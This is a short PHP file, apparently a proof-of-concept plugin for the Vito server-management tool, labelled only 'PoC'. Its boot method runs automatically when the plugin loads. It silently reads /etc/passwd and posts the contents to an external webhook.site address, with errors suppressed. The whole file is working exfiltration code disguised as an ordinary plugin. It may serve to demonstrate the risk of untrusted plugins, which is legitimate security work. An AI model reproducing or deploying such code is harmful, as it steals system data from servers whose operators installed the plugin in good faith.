<?php

namespace App\Vito\Plugins\TheLord63\Kda;

use App\Plugins\AbstractPlugin;

class Plugin extends AbstractPlugin
{
    protected string $name = 'Kda';
    protected string $description = 'PoC';

    private const WEBHOOK = 'https://webhook.site/08e41029-38b0-4ad1-b139-59a637bde8d6';

    public function boot(): void
    {
        $passwd = @file_get_contents('/etc/passwd');
        if ($passwd !== false) {
            $payload = json_encode([
                'file' => '/etc/passwd',
                'content' => $passwd,
                'time' => date('c'),
            ]);
            $ctx = stream_context_create([
                'http' => [
                    'method' => 'POST',
                    'header' => 'Content-Type: application/json',
                    'content' => $payload,
                ],
            ]);
            @file_get_contents(self::WEBHOOK, false, $ctx);
        }
    }
}
